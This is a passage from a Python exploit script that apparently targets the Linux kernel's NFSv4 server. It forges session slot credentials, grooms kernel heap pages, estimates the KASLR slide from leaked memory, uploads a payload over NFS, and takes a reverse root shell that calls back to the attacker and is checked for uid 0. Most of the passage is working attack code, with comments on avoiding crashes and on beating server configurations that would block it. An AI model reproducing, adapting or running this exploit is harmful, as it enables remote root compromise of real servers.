    ch.arm_candidate(sid, asrc)
    blob, _full = replay_window(ch, sid, anchor, label="vfy")
    a_off = veh["off"][anchor]
    wm = Z.window_mod(a_off)
    good, bad = 0, []
    for dst, addr in sorted(veh["forged"].items()):
        o = veh["off"][dst] - wm
        if not (0 <= o and o + SLOT_SIZE <= len(blob)):
            bad.append("victim %d not visible" % dst)
            continue
        r = Z.parse_slot_bytes(blob[o:o + SLOT_SIZE])
        probs = Z.victim_record_ok(r, addr)
        if probs:
            bad.append("%d: %s" % (dst, probs))
        else:
            good += 1
    recs = Z.slot_records(blob)
    # only the records that are inside THIS vehicle's page AND are one of its
    # 42 mapped offsets: the window of a low anchor also exposes page+1, where
    # another session's primed slots live (their cr_group_info is a live
    # group_info -- flagged by mistake by a blanket record_cred_safe()).
    own = set(veh["off"].values())
    checked = 0
    gi_stats = dict(n=0, ngroups0=0, other=0, unusable=0, anchor_armed=0)
    for r in recs:
        off = wm + r["o"]
        if off not in own or off + SLOT_SIZE > 0x1000:
            continue
        checked += 1
        if off == a_off and r["gi"] == C2.GROUP_INFO:
            gi_stats["anchor_armed"] = 1       # the arm tag, disarmed later
            continue
        if r["gi"]:
            # a primed slot owns its own groups_alloc(0) (kmalloc-8, usage 1,
            # ngroups 0): that is free-path safe.  Anything else is not.
            gi_stats["n"] += 1
            if KCX.on:
                try:
                    raw = KCX.read(r["gi"], 8)
                    ng = struct.unpack_from("<I", raw, 4)[0]
                    us = struct.unpack_from("<I", raw, 0)[0]
                except ValueError:
                    ng, us = -1, 0
                if ng == 0 and us >= 1:
                    gi_stats["ngroups0"] += 1
                else:
                    gi_stats["other"] += 1
                    bad.append("off %#x: gi=%#x ngroups=%d usage=%d (not our "
                               "prime group_info)" % (off, r["gi"], ng, us))
            else:
                gi_stats["ngroups0"] += 1        # construction (prime_clean)
        else:
            gi_stats["unusable"] += 1
        ok, why = Z.record_cred_safe(r, set(veh["forged"].values()))
        if not ok and not r["gi"]:
            bad.append("off %#x: %s" % (off, why))
    census = dict(n=len(recs), own_checked=checked, gi=gi_stats,
                  gi_set=sum(1 for r in recs if r["gi"]),
                  null_uid=sum(1 for r in recs if r["uid"] == 0xFFFFFFFF),
                  flavor1=sum(1 for r in recs if r["flavor"] == 1),
                  flavor0=sum(1 for r in recs if r["flavor"] == 0),
                  init=sum(1 for r in recs
                           if r["flags"] & C2.NFSD4_SLOT_INITIALIZED))
    rec("vehicle_verify", tag=veh["tag"], good=good, records=len(recs),
        bad=bad, gate=not bad, census=census, anchor_off=hx(a_off),
        first=[hx(r["principal"]) for r in recs[:3]],
        first_uid=[hx(r["uid"]) for r in recs[:3]])
    if fatal:
        Z.need(not bad, "%s: forge verification failed: %s", veh["tag"], bad)
        return True
    return bad


def vehicle_disarm(ch, veh):
    """Disarm every armed slot (the forged creds must survive: no store)."""
    left = 0
    forged_dst = set(veh["forged"])
    for a in list(ch.armed_log):
        if a["sid"] != veh["sid"]:
            continue
        if a.get("t") in forged_dst:
            continue
        try:
            st = ch.store(a["sid"], a["w"], Z.build_disarm(), "disarm",
                          succ_idx=a.get("t"))
        except (Z.Abort, C2.Refuse) as exc:
            log("[V] disarm of %s failed: %s" % (a.get("w"), exc))
            left += 1
            continue
        if st in Z.STORE_TOLERANT:
            ch.armed_log = [x for x in ch.armed_log
                            if not (x["sid"] == a["sid"] and x["w"] == a["w"])]
        else:
            left += 1
    rec("vehicle_disarm", tag=veh["tag"], left=left)
    Z.need(left == 0, "%s: %d slot(s) still armed", veh["tag"], left)


def vehicle_destroy(ch, veh):
    st, body, _f = ch.cn.call([Z.p32(Z.OP_DESTROY) + veh["sid"]],
                              label="veh_destroy")
    s2 = Z.walk(body)[0]
    rec("vehicle_destroy", tag=veh["tag"], rpc=st, status=s2,
        order=[hx(veh["forged"][d]) for d in sorted(veh["forged"])])
    Z.need(st == Z.E_OK and s2 == 0, "%s: DESTROY -> %s/%s", veh["tag"], st, s2)


# ------------------------------------------- correction #1: the strict stage
STAGES = []


# ------------------------------------------------------- correction #1 (e)
class TF2Chain(Z5.SafeChain):
    """SafeChain with a strict victim-page gate (correction #1).

    zf_exploit5.py:410 tolerates ONE writer with a foreign successor.  That is
    also the benign, EXPECTED shape of a saturated page: the top slot (offset
    0xF60) has the page's 64-byte tail as its successor, so `len(bad) == 1`
    measured on every fresh saturated victim (`victim_page_census`).  The
    literal `len(bad) == 0` would therefore reject every victim (measured
    0/many), so the strict gate is split in two:
      * here: `len(bad) <= 1` and the census is recorded;
      * in run_endgame, after the wire map: the map must be the complete
        bijection onto the 0x60 grid (a foreign object breaks the chain) AND
        the single `bad` writer must be the top slot (offmap == 0xF60)."""

    def store(self, sid, idx, tag, label="store", succ=None, succ_idx=None):
        """`Chain.store` + one retry law: a 11002 (replay cache), a 10063
        (misordered) or a 10076 (false retry) means NOTHING was stored -- the
        mark/forge/arm must then be re-sent with the next seqid instead of
        aborting the run (measured: a forge that replayed instead of storing,
        i.e. sl_seqid collided with our tracked value)."""
        st = super().store(sid, idx, tag, label, succ, succ_idx)
        n = 0
        while st in (Z.E_REPLAY_CACHE, Z.E_MISORDERED, Z.E_FALSE_RETRY) and n < 4:
            n += 1
            q = self.seqid.get((sid, idx), 1)
            self.seqid[(sid, idx)] = (q + 1) & 0xFFFFFFFF
            st = super().store(sid, idx, tag, "%s_r%d" % (label, n), succ,
                               succ_idx)
        if n:
            rec("store_retry", sid=sid.hex(), idx=idx, label=label, tries=n,
                status=st, name=Z.status_name(st))
        return st

    def discover_pair(self, sid, w, nslots, succ=None):
        """Z5.discover_pair with a HARD disarm (store_sweep, E_OK required).

        Measured on inst-1 (`nfsd4_sequence_done+0xb4`, CR2=0xfffffe0000000008):
        the inherited disarm tolerates 10076/10063 (`STORE_TOLERANT`,
        zf_exploit3.py:212), i.e. the disarm sometimes does NOT land.  The
        successor then keeps cr_group_info = GROUP_INFO (the arm tag's value),
        and the NEXT store on that slot -- the vehicle forge, the victim
        re-prime, or anything else -- runs free_svc_cred() ->
        put_group_info(GROUP_INFO) -> write into the read-only
        cpu_entry_area -> oops.  So: the disarm must return E_OK, else the
        whole session is poisoned and is abandoned (leaked, never stored on
        again, never destroyed)."""
        succ = self.succ_of(sid) if succ is None else succ
        if not self.discover_fix:
            return super().discover_pair(sid, w, nslots, succ)
        r = self.mark(sid, w, nslots)
        if r["kind"] != "pair":
            self.veto.setdefault(sid, set()).add(w)
            if r["kind"] == "tail":
                self.foreign.setdefault(sid, set()).add(w)
            self.log("[D] w=%s: %s (status=%s hits=%s)", w, r.get("why"),
                     Z.status_name(r.get("status")), r.get("hits"))
            return None
        t = r["succ"]
        succ[w] = t
        self.seqid[(sid, t)] = r["q"]
        st, q, tried = store_sweep(self, sid, w, Z.build_disarm(), "disarm", 1)
        if st not in Z.STORE_OK:
            rec("disarm_hard_fail", sid=sid.hex(), w=w, t=t, status=st,
                name=Z.status_name(st), n=len(tried))
            raise C2.Refuse("hard disarm of succ %s via %s -> %s: the slot keeps "
                            "cr_group_info=GROUP_INFO, session poisoned"
                            % (t, w, Z.status_name(st)))
        self.disarmed.setdefault(sid, {})[t] = True
        self.pairs.setdefault(sid, []).append((w, t))
        v = Z.seqid_after_store(Z.ARM_L)
        self.seqid[(sid, t)] = ((v or 0) + 1) & 0xFFFFFFFF
        self.log("[D] mark w=%s -> succ %s (10076 proven, 68 B copy); hard "
                 "disarmed (E_OK), next seqid on succ=%#x", w, t,
                 self.seqid[(sid, t)])
        return t

    def p1_victim(self, index=0):
        n = self.p.victim_slots
        self.ident = Z.make_ident(index, nslots=n)
        Z.assert_unique_identities(self.idents + [self.ident])
        self.idents.append(self.ident)
        sid, cached, reqs = self.new_slot_session(self.p.maxresp_cached, n,
                                                  "create_victim")
        Z.need(cached == self.p.maxresp_cached and reqs >= n,
               "granted cached=%d maxreqs=%d (need %d/%d)", cached, reqs,
               self.p.maxresp_cached, n)
        # TF-A's slide lever: conns allocated RIGHT AFTER CREATE_SESSION.  They
        # put tcp_prot/text pointers in the kmalloc-64 page that becomes
        # page+1 of the slot page, i.e. the part the OOB window leaks.  Without
        # it page+1 is empty and the remote slide vote sees 0 text words
        # (measured i31: 24 windows, words=0).
        nconn = (int(os.environ.get("TF_NCONN", "64"))
                 if os.environ.get("TF_SPRAY", "1") != "0" else 0)
        if nconn:
            made = self.bind_conns(sid, nconn)
            rec("spray", sid=sid.hex(), n=nconn, made=made,
                socks=len(self.socks))
            log("[S] conn spray: %d/%d conn(s) bound after CREATE_SESSION"
                % (made, nconn))
        ok = self.prime_victim(sid, min(n, self.p.prime_count), self.ident)
        Z.need(ok >= min(n, self.p.prime_count) - 2, "only %d/%d slots primed",
               ok, min(n, self.p.prime_count))
        self.vsid = sid
        self.armed = dict(sid=sid, w=None, t=None, status=None, seqid=None)
        self.armed_at, self.last_renew = None, time.time()
        self.succ = {i: None for i in range(n)}
        self.succm[sid] = self.succ
        self.pairs[sid] = []
        found = self.discover(sid, n, self.succ)
        Z.need(found >= self.p.min_pairs, "only %d mark-proven pair(s) found "
               "(need %d): discovery failed", found, self.p.min_pairs)
        if self.p.victim_slots >= Z.SLOTS_PER_PAGE:
            bad = (self.foreign.get(sid, ()) if self.discover_fix
                   else self.veto.get(sid, ()))
            rec("victim_page_census", sid=sid.hex(), foreign=len(bad),
                bad=sorted(bad), len_bad_eq_0=(len(bad) == 0),
                vetoed=len(self.veto.get(sid, ())))
            Z.need(len(bad) <= 1, "%d candidate(s) had no in-session successor "
                   "(need <= 1: the top slot's successor is the page tail)",
                   len(bad))
        self.reprime_all(sid, self.ident, n)
        self.scan_fillers(label="after P1 discovery")
        self.log("[P1] victim %s ident %s (%d primed, %d/%d writers proven by "
                 "%d mark(s), %d probe(s), %d vetoed; uid_base %d)", sid.hex(),
                 self.ident, ok, found, n, self.marks, self.probes,
                 len(self.veto.get(sid, ())), Z.UID_BASE)
        self.rd["phases"]["1"] = dict(sid=sid.hex(), ident=self.ident.tag,
                                     gid_base=self.ident.gid_base,
                                     uid_base=Z.UID_BASE, primed=ok,
                                     pairs=found, marks=self.marks,
                                     probes=self.probes,
                                     vetoed=len(self.veto.get(sid, ())))
        self.phase("p1")
        return found


def stage(name, ok, **kw):
    """One (stage, ok) row per end-game step: the per-stage success rate."""
    STAGES.append(dict(stage=name, ok=bool(ok)))
    rec("stage", name=name, ok=bool(ok), **kw)
    if QUIET:
        extra = ""
        if name == "slide" and kw.get("slide"):
            extra = " (%s)" % kw["slide"]
        log("[stage] %-24s %s%s" % (name, "ok" if ok else "FAIL", extra))
    return ok


def kc_chunk(addr, label=""):
    """Instrument only: the 6 qwords of a kmalloc-64 chunk + its slab page."""
    if not KCX.on:
        return None
    raw = KCX.read(addr, CN)
    fp = struct.unpack_from("<Q", raw, C64_FREEPTR)[0]
    d = dict(addr=hx(addr), raw=raw.hex(), fp=hx(fp),
             freed=(not KCX.canon(fp) and fp != 0),
             w00=hx(struct.unpack_from("<Q", raw, 0)[0]),
             w10=hx(struct.unpack_from("<Q", raw, 0x10)[0]),
             w18=hx(struct.unpack_from("<Q", raw, 0x18)[0]),
             w20=hx(struct.unpack_from("<Q", raw, 0x20)[0]),
             w28=hx(struct.unpack_from("<Q", raw, 0x28)[0]),
             w30=hx(struct.unpack_from("<Q", raw, 0x30)[0]),
             page=KCX.page(addr))
    rec("kc_chunk", label=label, **d)
    return d


def kc_conn(addr, ch, label="conn"):
    """Instrument only: is the chunk at `addr` a live nfsd4_conn on socket X?"""
    if not KCX.on:
        return None
    raw = KCX.read(addr, CN)
    cb_ = struct.unpack_from("<Q", raw, 0x28)[0]
    xp = struct.unpack_from("<Q", raw, 0x10)[0]
    nx = struct.unpack_from("<Q", raw, 0x18)[0]
    pr = struct.unpack_from("<Q", raw, 0x20)[0]
    ses = struct.unpack_from("<Q", raw, 0x30)[0]
    d = dict(P_is_conn=(cb_ == SYMS.get("nfsd4_conn_lost")),
             cb=hx(cb_), conn_lost=hx(SYMS.get("nfsd4_conn_lost")),
             xp=hx(xp), nx=hx(nx), pr=hx(pr),
             self_link=(xp != 0 and nx == pr == xp + C2.XPT_USERS_OFF),
             head_next=(hx(KCX.q(xp + C2.XPT_USERS_OFF))
                        if KCX.canon(xp) else None),
             head_is_u=((KCX.q(xp + C2.XPT_USERS_OFF) == addr + 0x18)
                        if KCX.canon(xp) else None),
             session=hx(ses),
             sid_match=(bool(KCX.canon(ses)) and
                        KCX.read(ses + 56, 16) == ch.carrier),
             page=KCX.page(addr), raw=raw.hex())
    rec("kc_conn", label=label, addr=hx(addr), **d)
    return d


def vehicle_plan_n(veh, n):
    """`vehicle_plan` for n forged victims (n=1 for the single-slot vehicle).

    Same rules as tf_live_endgame.vehicle_plan: the anchor is the lowest mapped
    successor, every victim sits above d+0xc0, principals are assigned in
    ascending SLOT INDEX == nfsd4_free_session's kfree order (descending
    address), and every forged record must be visible in the anchor window."""
    sid, succ, off = veh["sid"], veh["succ"], veh["off"]
    pairs = [(s, t) for s, t in sorted(succ.items())
             if t is not None and off.get(t) is not None
             and off.get(s) is not None]
    Z.need(len(pairs) >= n + 1, "%s: only %d mapped pair(s) for n=%d",
           veh["tag"], len(pairs), n)
    pairs.sort(key=lambda p: off[p[1]])
    anchor_src, anchor = pairs[0]
    d_off = off[anchor] - Z.SLOT_STRIDE
    Z.need(off[anchor_src] == d_off, "%s: anchor writer offset mismatch",
           veh["tag"])
    # The anchor pair is RESERVED: vehicle_verify() arms it AFTER the forge,
    # so neither of its two slots may carry a forged cred.
    #   * dst == anchor_src: the verify would run a SEQUENCE on a slot whose
    #     cr_principal is the target -> nfsd4_sequence_done -> kfree(target)
    #     (measured i22: __slab_free+0x21b, then a 120 s RPC timeout);
    #   * dst == anchor: the forged anchor's own cred would be used by the
    #     replay branch (and could not be disarmed: "armed writer is itself
    #     forged", measured i23).
    #   * src == anchor/anchor_src: the forge store would run through the
    #     armed anchor pair (C7: put_group_info on GROUP_INFO -> oops).
    pool = [(s, t) for (s, t) in pairs
            if t not in (anchor, anchor_src) and s not in (anchor_src, anchor)
            and off[t] >= d_off + Z.VICTIM_MIN_MARGIN]
    Z.need(len(pool) >= n, "%s: only %d usable victim(s) for n=%d",
           veh["tag"], len(pool), n)
    # ascending SLOT INDEX (= nfsd4_free_session's order) but greedily, so no
    # pair's writer is another pair's victim (the vehicle chain is physical:
    # slot i's successor is often the slot at the next address).
    pool.sort(key=lambda p: p[1])
    chosen, used = [], set()
    for s, t in pool:
        if len(chosen) >= n:
            break
        if s in used or t in used:
            continue
        chosen.append((s, t))
        used.update((s, t))
    Z.need(len(chosen) == n, "%s: only %d disjoint pair(s), need %d",
           veh["tag"], len(chosen), n)
    chosen.sort(key=lambda p: p[1])                    # ascending SLOT INDEX
    Z.need(len({p[1] for p in chosen}) == n and len({p[0] for p in chosen}) == n,
           "%s: pairs are not disjoint", veh["tag"])
    if n >= 3:
        Z.need(d_off <= Z.ARM_D_MAX_FOR3, "%s: d=%#x above the 3-forge limit",
               veh["tag"], d_off)
    wm = Z.window_mod(off[anchor])
    for _s, t in chosen:
        o = off[t] - wm
        Z.need(0 <= o and o + SLOT_SIZE <= 4096,
               "%s: victim %d (off %#x) is outside the anchor window",
               veh["tag"], t, off[t])
    return dict(anchor=anchor, anchor_src=anchor_src, d_off=d_off,
                plan=[dict(src=s, dst=t, off=off[t]) for s, t in chosen])


def build_vehicle_verified(ch, tag, principals):
    """(d) build the vehicle AFTER the target is chosen, forge, verify; a
    rejected vehicle is LEAKED (never destroyed: its forged slots are live
    cr_principal pointers) and a fresh one is built.  `vehicle_verify` is
    retried, never bypassed."""
    tries = int(os.environ.get("TF_VEH_TRIES", "3"))
    last = None
    for k in range(tries):
        t0 = time.time()
        try:
            veh = build_vehicle(ch, "%s_%d" % (tag, k))
        except (Z.Abort, C2.Refuse, C2.ListBug) as exc:
            last = exc
            rec("vehicle_reject", tag=tag, k=k, why=str(exc)[:300])
            continue
        vp = vehicle_plan_n(veh, len(principals))
        # Every arm left behind by wire_map (a failed replay leaves one) must
        # be cleared BEFORE the forge: once a slot carries a forged cred it can
        # no longer serve as the writer of its own disarm ("armed writer is
        # itself forged", measured i23) and a store on it runs
        # free_svc_cred(kfree(forged principal)) (measured i22,
        # __slab_free+0x21b).  A failed pre-disarm poisons the session: leak it.
        try:
            disarm_vehicle_strict(ch, veh)
        except (Z.Abort, C2.Refuse) as exc:
            last = exc
            rec("vehicle_reject", tag=tag, k=k,
                why="pre-disarm: %s" % str(exc)[:200])
            continue
        if KCX.on and KC_SESS:
            # PRE-CONTROL (probe_vpage style): the vehicle page must be 100 %
            # ours before anything is forged into it (inuse == 42, all 42
            # slots on the 0x60 grid of one page, every cred free-path safe).
            kc_vehicle_audit(ch, veh, principals[0] if principals else None)
        # S2: a forged store can be refused (10063/10076/11002 when a stray
        # store/allocation moved the slot seqid between disarm and forge:
        # measured "vB_0: forge store -> 10063/SEQ_MISORDERED" aborting a run
        # before the trigger).  Leak that vehicle like a parked one and build a
        # fresh one instead of aborting.
        try:
            vehicle_forge(ch, veh, vp, principals)
        except (Z.Abort, C2.Refuse) as exc:
            last = exc
            rec("vehicle_reject", tag=tag, k=k,
                why="forge: %s" % str(exc)[:200])
            ch.armed_log = [x for x in ch.armed_log
                            if not (x["sid"] == veh["sid"])]
            continue
        bad = vehicle_verify(ch, veh, vp, fatal=False)
        if bad:
            # PARK: never DESTROY (put_group_info on an armed/forged page is a
            # #PF on the read-only IDT) and never store on a forged slot
            # (measured __slab_free+0x21b from kfree(garbage cr_principal)).
            last = "bad=%s" % bad[:3]
            rec("vehicle_parked", tag=tag, k=k, bad=bad[:6], why="verify")
            continue
        veh["vp"] = vp
        # every armed slot must be disarmed (E_OK) before the DESTROY, else the
        # successor keeps cr_group_info = GROUP_INFO and put_group_info() at
        # DESTROY writes into cpu_entry_area.
        disarm_vehicle_strict(ch, veh)
        if KCX.on and KC_SESS:
            kc_vehicle_audit(ch, veh, principals[0] if principals else None)
        stage("vehicle_%s" % tag, True, k=k, seconds=round(time.time() - t0, 2),
              sid=veh["sid"].hex(), principals=[hx(a) for a in principals],
              offs=[hx(p["off"]) for p in vp["plan"]])
        return veh
    stage("vehicle_%s" % tag, False, why=str(last)[:200])
    raise Z.Abort("%s: no verified vehicle in %d attempt(s): %s",
                  tag, tries, last)


def destroy_vehicle(ch, veh, expect=(), label="destroy"):
    """One RPC: DESTROY_SESSION -> nfsd4_del_conns (frees the session's conn)
    then free_session_slots -> free_svc_cred per slot in ascending index, i.e.
    descending address for our forged principals.  No alloc_conn."""
    vehicle_destroy(ch, veh)
    out = []
    for a in expect:
        d = kc_chunk(a, "%s:%s" % (label, hx(a)))
        if d is not None:
            out.append((a, d["freed"]))
    return out


def conn_by_sequence(ch, X, label="conn", sid=None):
    """(b) SEQUENCE(AUTH_NULL) on the fresh socket X.  AUTH_NULL == no request
    group_info, so alloc_conn() (nfsd4_sequence, nfsd4state.c:3982) is the first
    kmalloc-64 of the request and takes the freelist head.

    `sid` should be a session of a DEDICATED client (see conn_client): every
    CREATE_SESSION queues nfsd4_probe_callback() for the client it belongs to,
    and that worker walks cl->cl_sessions -> se_conns (nfsd4callback.c:1355).
    On the shared harness clientid that walk reaches this conn after it has
    been recycled into the payload (cn_persession.next = payload word) and
    oopses (measured i26)."""
    # A slot seqid is per-session: the carrier's counter (ch.cn.seq) means
    # 10063 on the fresh control session, whose slot 0 is at sl_seqid 0.
    tgt = sid or ch.carrier
    seqid = 1 if sid is not None else (ch.cn.seq + 1)
    if sid is None:
        ch.cn.seq = seqid
    st = X.call(Z.compound(b"", [Z.op_sequence(tgt, seqid, 0, 0)]),
                cred=None, label=label)[0]
    rec("conn_seq", label=label, status=st, carrier=tgt.hex(),
        seqid=seqid, auth="null")
    Z.need(st == Z.E_OK, "SEQUENCE(AUTH_NULL) on X -> %s", Z.status_name(st))
    return st


# ------------------------------------------------------------------ the run
def _slide_module():
    """TF-A's remote-only slide voter, if it has been published meanwhile."""
    try:
        import tf2_slide as S                                      # noqa: PLC0415
    except Exception:                                             # noqa: BLE001
        return None
    for nm in ("vote", "vote_slide", "slide_from_window", "slide_of"):
        fn = getattr(S, nm, None)
        if callable(fn):
            return fn
    return None


def vote_window(blob, ch, tag=""):
    """One window -> (slide|None, info).  TF-A's voter when it exists, the
    zf_exploit3 pass-1 ballot otherwise.

    Two return conventions coexist: `tf2_slide.vote()` returns
    `(accepted: bool, info)` with the slide in `info["slide"]`, while
    `zf_exploit3.vote_slide()` returns `(slide|None, info)`.  Reading a bool
    as a slide feeds 0/1 into the payload (measured cross-VM: the callback
    pointer became `cumh+0` and oopsed)."""
    fn = _slide_module()
    if fn is not None:
        try:
            out = fn(blob)
            if isinstance(out, tuple):
                sl, info = out
            else:
                sl, info = out, dict(voter="tf2_slide")
            info = dict(info or {})
            info["voter"] = "tf2_slide"
            if isinstance(sl, bool):
                sl = info.get("slide") if sl else None
            if "best_hits" not in info and "hits" in info:
                info["best_hits"] = info["hits"]
            if "n_words" not in info:
                w = info.get("words")
                info["n_words"] = len(w) if isinstance(w, (list, tuple)) else w
            if "reason" not in info or not info["reason"]:
                info["reason"] = "accepted" if sl is not None else "rejected"
            return sl, info
        except Exception as exc:                                  # noqa: BLE001
            rec("slide_voter_error", tag=tag, error=repr(exc)[:200])
    sl, info = Z.vote_slide(blob, ch.p.slide_profile, blind=False)
    info = dict(info)
    info["voter"] = "zf3.vote_slide"
    return sl, info


def install_helper():
    """Upload experiments/tf2_payload.sh to CMD over NFS, so a remote attacker
    does not need any out-of-band write access to the server."""
    src = os.environ.get("TF_PAYLOAD_SRC") or os.path.join(HERE, "tf2_payload.sh")
    try:
        with open(src, "rb") as fh:
            data = fh.read()
        import nfs2root_final as F
        F.write_file(HOST, PORT, CMD, data)
        rec("helper_install", path=CMD, bytes=len(data))
        log("[*] helper installed over NFS: %s (%d B)" % (CMD, len(data)))
    except Exception as exc:                                # noqa: BLE001
        log("[!] helper upload failed (%r); check --export (server-side "
            "export path) and that it is writable; assuming %s is already "
            "in place" % (exc, CMD))


def _shell_cfg_path():
    """Server-side path of the callback config: next to the helper in the
    export (the attacker can write it over NFS, unlike the server's /tmp)."""
    return os.environ.get("TF_SHELL_EXPORT_CFG") or (
        os.path.dirname(CMD) + "/.tf_shell")


def shell_publish(host, port):
    """Write "<host> <port>" into the export so the helper can call back,
    whichever machine the attacker runs on.  Fixed-width record: a shorter
    new value must not leave the tail of an older one."""
    path = _shell_cfg_path()
    data = (("%s %d" % (host, port)).ljust(63)[:63] + "\n").encode()
    try:
        import nfs2root_final as F
        F.write_file(HOST, PORT, path, data)
        rec("shell_publish", path=path, host=host, port=port)
        log("[SH] callback config -> %s (%s:%d)" % (path, host, port))
    except Exception as exc:                                # noqa: BLE001
        log("[SH] could not write %s over NFS: %r (check --export and that "
            "the export is writable)" % (path, exc))


def shell_arm():
    """Listen for the reverse root shell and tell the payload where to call."""
    import socket as _sock
    ls = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
    ls.setsockopt(_sock.SOL_SOCKET, _sock.SO_REUSEADDR, 1)
    ls.bind((SHELL_LISTEN, SHELL_PORT))
    ls.listen(8)
    port = ls.getsockname()[1]
    with open(SHELL_CFG, "w") as fh:
        fh.write("%s %d\n" % (SHELL_CONNECT, port))
    os.chmod(SHELL_CFG, 0o644)
    rec("shell_arm", listen="%s:%d" % (SHELL_LISTEN, port),
        connect="%s:%d" % (SHELL_CONNECT, port), cfg=SHELL_CFG)
    log("[SH] root shell will call back to %s:%d (cfg %s)"
        % (SHELL_CONNECT, port, SHELL_CFG))
    return ls, port


# The marker is printed by expansion (printf), so the command echo readline
# sends back contains "__TF2_SHELL_%s__" but not the marker itself.  Matching
# the literal marker used to fire on the echo, before id's output arrived.
SHELL_PROBE = ("id; grep -E '^(Uid|Gid|CapEff):' /proc/self/status; "
               "uname -r; printf '__TF2_SHELL_%s__\\n' OK\n")


def _tty_relay(c):
    import select
    import sys as _sys
    while True:
        r, _w, _x = select.select([_sys.stdin, c], [], [], 300)
        if c in r:
            d = c.recv(4096)
            if not d:
                return
            _sys.stdout.write(d.decode("utf-8", "replace"))
            _sys.stdout.flush()
        if _sys.stdin in r:
            line = _sys.stdin.readline()
            if not line:
                return
            c.sendall(line.encode())


def shell_take(ls, timeout=None):
    """Accept the callback, prove it is uid 0, optionally hand over the tty."""
    timeout = SHELL_TIMEOUT if timeout is None else timeout
    ls.settimeout(timeout)
    try:
        c, peer = ls.accept()
    except OSError as exc:
        rec("shell", accepted=False, why=str(exc)[:120])
        return None
    out = b""
    try:
        c.settimeout(max(3.0, timeout))
        c.sendall(SHELL_PROBE.encode())
        t0 = time.time()
        while time.time() - t0 < timeout:
            try:
                d = c.recv(4096)
            except OSError:
                break
            if not d:
                break
            out += d
            if b"__TF2_SHELL_OK__" in out:
                break
    except OSError as exc:
        rec("shell_io_error", error=str(exc)[:120])
    text = out.decode("utf-8", "replace")
    root = "uid=0" in text and "CapEff:\t000001ffffffffff" in text
    rec("shell", accepted=True, peer="%s:%d" % (peer[0], peer[1]), uid0=root,
        output=text[-1500:])
    stage("shell", root, bytes=len(out))
    log("[SH] root shell from %s:%d (uid0=%s):\n%s"
        % (peer[0], peer[1], root, text.strip()[:800]))
    if SHELL_INTERACTIVE:
        log("[SH] handing over stdin/stdout (EOF to leave)")
        try:
            c.settimeout(None)
            _tty_relay(c)
        except Exception as exc:                            # noqa: BLE001
            rec("shell_tty_error", error=str(exc)[:120])
    try:
        c.close()
    except OSError:
        pass
    return text


def cand_is_armed(trips, t):
    """Would the end-game store ON the armed successor `t`?"""
    for c in trips:
        if t in c["idx"]:
            return True
    return False


def gid_census(ch, blob, offmap, ot, sid=None):
    """Wire-only: did the target keep our AUTH_UNIX gids?  Accumulating.

    svcauth_unix_set_client() runs for every non-NULL nfsd RPC and, when a
    userspace listener (rpc.mountd --manage-gids / rpc.idmapd) serves the
    auth.unix.gid cache, REPLACES rq_cred.cr_group_info with the server's
    group_info for cr_uid.  For a uid absent from the server's passwd/group
    database that is groups_alloc(0): a kmalloc-8 object, ngroups=0.
    copy_cred() then stores that object, so the kmalloc-64 triplet the
    endgame needs cannot exist.

    The census runs on each endgame victim's own wire map, i.e. it allocates
    nothing and perturbs nothing.  (An earlier version built a throwaway
    victim before the slide; its leaked 42-slot session then landed the first
    slide groom on the wrong page -- measured "0 record(s), broken grid" and
    "arm of pair 41->29 was not stored" -- and destroying it panicked the
    kernel in free_client().)  It is wire-only: 64-alignment of the leaked gi
    pointers is the discriminator (a real 64-byte group_info is always
    64-aligned; a replaced 8-byte groups_alloc(0) is aligned only 1/8 of the
    time).  A single victim may expose only a handful of creds, so the
    counters accumulate; `blocked` stays None until the evidence is real.
    TF_KC adds the ngroups sample to the record.
    """
    trip, gis = triplets_from_blob(blob or b"", offmap, ot)
    ncred = 0
    samples = []
    # Uids whose *replacement* group_info is 64-byte sized (ngroups 7..14):
    # the only foothold that could turn a blocked target into a working
    # over-release of the auth.unix.gid cache object (see
    # probe_gid_overrelease.py).  On an unknown-uid target this stays empty.
    gid64 = []
    for oj in sorted(offmap.values()):
        if oj <= ot:
            continue
        r = parse_rec(blob or b"", ot, oj)
        if r and r["gi"] and r["flavor"] == 1:
            ncred += 1
            if r["gi"] in gis and len(gid64) < 16:
                ng = None
                if KCX.on:
                    try:
                        ng = struct.unpack_from(
                            "<I", KCX.read(r["gi"], 8), 4)[0]
                    except ValueError:
                        ng = None
                # Without kcore, alignment alone is advisory (1/8 of the
                # kmalloc-8 replacement objects land on a 64-byte boundary).
                if ng is None or 7 <= ng <= 14:
                    gid64.append(r["uid"])
            if KCX.on and len(samples) < 4:
                try:
                    samples.append(struct.unpack_from(
                        "<I", KCX.read(r["gi"], 8), 4)[0])
                except ValueError:
                    pass
    aligned = len(gis)
    acc = getattr(ch, "_tf2_gid_acc", None)
    if acc is None:
        acc = dict(victims=0, candidates=0, aligned=0, triplets=0,
                   ngroups=[], gid64=[], blocked=None)
        ch._tf2_gid_acc = acc
    acc["victims"] += 1
    acc["candidates"] += ncred
    acc["aligned"] += aligned
    acc["triplets"] += len(trip)
    if samples and len(acc["ngroups"]) < 8:
        acc["ngroups"].extend(samples)
    for u in gid64:
        if u not in acc["gid64"] and len(acc["gid64"]) < 16:
            acc["gid64"].append(u)
    # A real 64-byte group_info is always 64-aligned, so a healthy target is
    # aligned == candidates; the 1/8 chance alignment of a kmalloc-8 object
    # needs >=10 visible creds before "mostly unaligned" means anything.
    block_min = max(10, PREFLIGHT_MIN_GI // 2)
    if acc["triplets"] > 0 or (acc["candidates"] >= PREFLIGHT_MIN_GI
                               and acc["aligned"] * 2 >= acc["candidates"]):
        acc["blocked"] = False
    elif (acc["candidates"] >= block_min
          and acc["aligned"] * 2 < acc["candidates"]):
        acc["blocked"] = True
    blocked = acc["blocked"]
    why = (
        "gid preflight: only %d/%d visible slot creds over %d victim(s) "
        "point at a 64-byte group_info.  This target replaces the AUTH_UNIX "
        "wire gids: svcauth_unix_set_client() served auth.unix.gid "
        "(rpc.mountd --manage-gids / rpc.idmapd), and uid(s) without local "
        "groups got groups_alloc(0) (ngroups sample %s).  The kmalloc-64 "
        "triplet cannot exist here; run mountd WITHOUT --manage-gids and "
        "without rpc.idmapd, or use another target.  (64-byte replacement "
        "group_infos seen for uids: %s -- empty means no over-release "
        "foothold either.)"
        % (acc["aligned"], acc["candidates"], acc["victims"], acc["ngroups"],
           acc.get("gid64", []))
    ) if blocked else None
    verdict = dict(blocked=blocked, why=why,
                   sid=None if sid is None else sid.hex(),
                   candidates=ncred, aligned=aligned, triplets=len(trip),
                   ngroups=samples, gid64_uids=sorted(set(gid64)),
                   anchor_off=hx(ot),
